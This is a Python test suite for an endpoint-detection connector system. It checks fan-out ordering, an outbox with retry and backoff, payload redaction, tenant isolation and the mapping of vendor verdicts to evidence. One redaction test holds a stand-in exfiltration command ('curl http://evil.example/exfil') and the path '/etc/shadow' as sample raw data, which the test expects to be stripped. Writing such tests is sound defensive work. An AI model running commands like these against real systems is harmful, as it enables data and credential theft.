"""EDR connector fan-out: ordering, outbox, redaction, tenancy, isolation, evidence."""

from __future__ import annotations

import math
from datetime import datetime, timedelta, timezone

import pytest

from shield.edr.evidence import VendorVerdict, evidence_from_verdict
from shield.edr.fake import FakeConnector
from shield.edr.fanout import (
    REDACTED,
    ConnectorError,
    ConnectorRegistry,
    EnforcementRecord,
    redact_payload,
)
from shield.edr.outbox import EdrOutbox
from shield.immunity.ontology import epistemic_class_for_sources, xb
from shield.schemas.antibody import find_forbidden_content
from tests.mesh_test_support import antibody

NOW = "2026-12-20T10:00:00Z"
T0 = datetime(2026, 12, 20, 10, 0, tzinfo=timezone.utc)


def record(**overrides) -> EnforcementRecord:
    values = {
        "tenant_id": "tenant-1",
        "decision": "contain",
        "rule_id": "rule-1",
        "severity": "high",
        "behavior_class": "reverse_shell",
        "occurred_at": NOW,
        "agent_ref": "agent:pseudonym-1",
        "host_ref": "host:pseudonym-1",
    }
    values.update(overrides)
    return EnforcementRecord(**values)


# -- fan-out ordering ----------------------------------------------------------------


def test_fanout_is_ordered_by_connector_name_not_registration_order():
    calls: list[str] = []

    class Recording(FakeConnector):
        def send(self, item):
            calls.append(self.name)
            super().send(item)

    registry = ConnectorRegistry()
    for name in ("gamma", "alpha", "beta"):
        registry.register(Recording(name=name, tenant_id="tenant-1"))

    result = registry.fanout(record())

    assert calls == ["alpha", "beta", "gamma"]
    assert result.sent == ("alpha", "beta", "gamma")
    assert result.failed == ()


def test_fanout_honours_an_explicit_name_subset():
    registry = ConnectorRegistry()
    for name in ("a", "b", "c"):
        registry.register(FakeConnector(name=name, tenant_id="tenant-1"))
    result = registry.fanout(record(), names=["c", "a"])
    assert result.sent == ("a", "c")
    assert result.skipped == ("b",)


# -- outbox -------------------------------------------------------------------------


def test_outbox_drops_oldest_entries_when_full(tmp_path):
    outbox = EdrOutbox(tmp_path / "outbox.jsonl", max_entries=3)
    for index in range(5):
        outbox.append(connector="vendor-a", tenant_id="tenant-1", payload={"sequence": index})

    entries = outbox.pending()
    assert [entry.payload["sequence"] for entry in entries] == [2, 3, 4]
    assert outbox.dropped_total == 2
    assert outbox.pending_count() == 3


def test_outbox_rejects_an_oversized_payload(tmp_path):
    outbox = EdrOutbox(tmp_path / "outbox.jsonl", max_payload_bytes=64)
    with pytest.raises(ValueError, match="exceeds"):
        outbox.append(connector="vendor-a", tenant_id="tenant-1", payload={"blob": "x" * 128})


def test_outbox_discards_a_malformed_line_without_losing_the_rest(tmp_path):
    path = tmp_path / "outbox.jsonl"
    outbox = EdrOutbox(path)
    outbox.append(connector="vendor-a", tenant_id="tenant-1", payload={"sequence": 1})
    path.write_text(path.read_text() + "not json\n", encoding="utf-8")
    outbox.append(connector="vendor-a", tenant_id="tenant-1", payload={"sequence": 2})
    assert [entry.payload["sequence"] for entry in outbox.pending()] == [1, 2]


def test_outbox_retries_with_exponential_backoff(tmp_path):
    outbox = EdrOutbox(tmp_path / "outbox.jsonl")
    flaky = FakeConnector(name="vendor-a", tenant_id="tenant-1", fail_times=3)
    registry = ConnectorRegistry(outbox=outbox)
    registry.register(flaky)

    result = registry.fanout(record())
    assert result.failed == ("vendor-a",)
    assert result.spooled == ("vendor-a",)
    assert outbox.pending_count() == 1

    stats = registry.flush_outbox(now=T0, base_backoff_seconds=30, max_backoff_seconds=120)
    assert (stats["failed"], stats["remaining"]) == (1, 1)
    entry = outbox.pending()[0]
    assert entry.attempts == 1
    assert entry.next_attempt_at == "2026-12-20T10:00:30Z"

    stats = registry.flush_outbox(now=T0 + timedelta(seconds=10))
    assert (stats["deferred"], stats["failed"]) == (1, 0)

    stats = registry.flush_outbox(now=T0 + timedelta(seconds=31))
    assert stats["failed"] == 1
    entry = outbox.pending()[0]
    assert entry.attempts == 2
    assert entry.next_attempt_at == "2026-12-20T10:01:31Z"  # 30 * 2^1 seconds later

    stats = registry.flush_outbox(now=T0 + timedelta(seconds=200))
    assert (stats["sent"], stats["remaining"]) == (1, 0)
    assert len(flaky.sent) == 1


def test_outbox_backoff_is_capped(tmp_path):
    outbox = EdrOutbox(tmp_path / "outbox.jsonl")
    registry = ConnectorRegistry(outbox=outbox)
    registry.register(FakeConnector(name="vendor-a", tenant_id="tenant-1", fail_times=10))
    registry.fanout(record())
    for step in range(6):
        registry.flush_outbox(now=T0 + timedelta(seconds=10_000 * step), base_backoff_seconds=30, max_backoff_seconds=60)
    entry = outbox.pending()[0]
    assert entry.attempts == 6
    assert entry.next_attempt_at == (T0 + timedelta(seconds=10_000 * 5) + timedelta(seconds=60)).isoformat().replace("+00:00", "Z")


# -- redaction ----------------------------------------------------------------------


def test_redaction_keeps_only_allowlisted_bounded_values():
    raw = {
        "tenant_id": "tenant-1",
        "command": "curl http://evil.example/exfil",
        "hostname": "workstation-9",
        "note": "A" * 400,
        "nested": {"path": "/etc/shadow", "ok": "kept"},
        "score": math.nan,
        "flag": True,
        "items": list(range(100)),
    }
    redacted = redact_payload(
        raw,
        allowed={"tenant_id", "note", "nested", "ok", "score", "flag", "items"},
        max_value_length=128,
    )

    assert redacted["tenant_id"] == "tenant-1"
    assert len(redacted["note"]) == 131  # 128 + "..."
    assert redacted["nested"] == {"ok": "kept"}  # unknown nested key dropped
    assert redacted["score"] == REDACTED
    assert redacted["flag"] is True
    assert redacted["items"] == list(range(16))  # capped
    assert "command" not in redacted and "hostname" not in redacted


def test_enforcement_record_carries_only_class_fields():
    payload = record().to_payload()
    assert set(payload) == {
        "tenant_id",
        "decision",
        "rule_id",
        "severity",
        "behavior_class",
        "occurred_at",
        "agent_ref",
        "host_ref",
    }
    assert find_forbidden_content(payload) == []


@pytest.mark.parametrize(
    ("overrides", "message"),
    [
        ({"rule_id": "192.168.1.10"}, "raw content"),
        ({"agent_ref": "alice@example.com/secret"}, "bounded opaque token"),
        ({"decision": "delete_everything"}, "decision must be one of"),
        ({"occurred_at": "2026-12-20T10:00:00"}, "timezone"),
    ],
)
def test_enforcement_record_rejects_unbounded_or_raw_values(overrides, message):
    with pytest.raises(ValueError, match=message):
        record(**overrides)


# -- tenant isolation ----------------------------------------------------------------


def test_fanout_never_crosses_tenants():
    first = FakeConnector(name="a", tenant_id="tenant-1")
    second = FakeConnector(name="b", tenant_id="tenant-2")
    registry = ConnectorRegistry()
    registry.register(first)
    registry.register(second)

    result = registry.fanout(record(tenant_id="tenant-1"))

    assert result.sent == ("a",)
    assert result.skipped == ("b",)
    assert len(first.sent) == 1 and second.sent == []


def test_outbox_replay_refuses_a_cross_tenant_entry(tmp_path):
    outbox = EdrOutbox(tmp_path / "outbox.jsonl")
    connector = FakeConnector(name="vendor-a", tenant_id="tenant-1")
    registry = ConnectorRegistry(outbox=outbox)
    registry.register(connector)
    outbox.append(connector="vendor-a", tenant_id="tenant-2", payload=record().to_payload())

    stats = registry.flush_outbox(now=T0)

    assert (stats["failed"], stats["remaining"]) == (1, 1)
    assert connector.sent == []


# -- connector failure isolation -----------------------------------------------------


def test_one_connector_failure_does_not_block_the_others():
    registry = ConnectorRegistry()
    registry.register(FakeConnector(name="bad", tenant_id="tenant-1", fail_times=10))
    registry.register(FakeConnector(name="good", tenant_id="tenant-1"))

    result = registry.fanout(record())  # must not raise

    assert result.sent == ("good",)
    assert result.failed == ("bad",)
    assert result.spooled == ()
    assert result.undelivered == ("bad",)


def test_outbox_write_failure_is_also_isolated(tmp_path):
    class BrokenOutbox(EdrOutbox):
        def append(self, **kwargs):
            raise OSError("disk full")

    registry = ConnectorRegistry(outbox=BrokenOutbox(tmp_path / "outbox.jsonl"))
    registry.register(FakeConnector(name="bad", tenant_id="tenant-1", fail_times=10))
    registry.register(FakeConnector(name="good", tenant_id="tenant-1"))

    result = registry.fanout(record())

    assert result.sent == ("good",)
    assert result.failed == ("bad",)
    assert result.spooled == ()


def test_verdict_collection_isolates_a_failing_connector():
    verdict = VendorVerdict(vendor="crowdstrike", tenant_id="tenant-1", label="malware")
    registry = ConnectorRegistry()
    registry.register(FakeConnector(name="a", tenant_id="tenant-1", verdicts=(verdict,)))
    registry.register(FakeConnector(name="b", tenant_id="tenant-1", fail_times=0))

    class FetchBoom(FakeConnector):
        def fetch_verdicts(self, *, limit=100):
            raise ConnectorError("vendor down")

    registry.register(FetchBoom(name="c", tenant_id="tenant-1"))
    registry.register(FakeConnector(name="other", tenant_id="tenant-2", verdicts=(verdict,)))

    assert registry.collect_verdicts(tenant_id="tenant-1") == (verdict,)


# -- verdict to evidence -------------------------------------------------------------


def verdict(**overrides) -> VendorVerdict:
    values = {
        "vendor": "crowdstrike",
        "tenant_id": "tenant-1",
        "label": "malware",
        "severity": 95,
        "behavior_class": "ransomware",
        "capabilities": ("encrypt", "network_egress", "made_up_capability"),
        "target_classes": ("user_documents", "made_up_target"),
        "confidence": 2.0,
        "observed_at": NOW,
    }
    values.update(overrides)
    return VendorVerdict(**values)


def test_verdict_maps_to_class_only_evidence():
    evidence = evidence_from_verdict(verdict(), tenant_id="tenant-1")

    assert evidence.source == "edr"
    assert evidence.label == "malicious"
    assert evidence.severity == "critical"
    assert evidence.behavior_class == "ransomware"
    assert evidence.capabilities == ("encrypt", "network_egress")
    assert evidence.target_classes == ("user_documents",)
    assert evidence.confidence == 1.0
    assert evidence.evidence_sources() == ("edr",)
    assert find_forbidden_content(evidence.to_dict()) == []


def test_unknown_verdict_fields_fail_towards_suspicious_not_benign():
    evidence = evidence_from_verdict(
        verdict(label="vendor-specific-verdict", behavior_class="not_a_class", confidence=-3),
        tenant_id="tenant-1",
    )
    assert evidence.label == "suspicious"
    assert evidence.behavior_class == "unknown_activity"
    assert evidence.confidence == 0.0


def test_verdict_cannot_cross_the_tenant_boundary():
    with pytest.raises(ValueError, match="tenant"):
        evidence_from_verdict(verdict(), tenant_id="tenant-2")


def test_edr_evidence_source_is_part_of_the_mesh_vocabulary():
    signed = antibody(sources=("edr",))
    assert signed.evidence_sources == ("edr",)
    # `edr` is an observation, so no new xb: ontology term is required.
    assert epistemic_class_for_sources(signed.evidence_sources) == xb("EpistemicObservation")
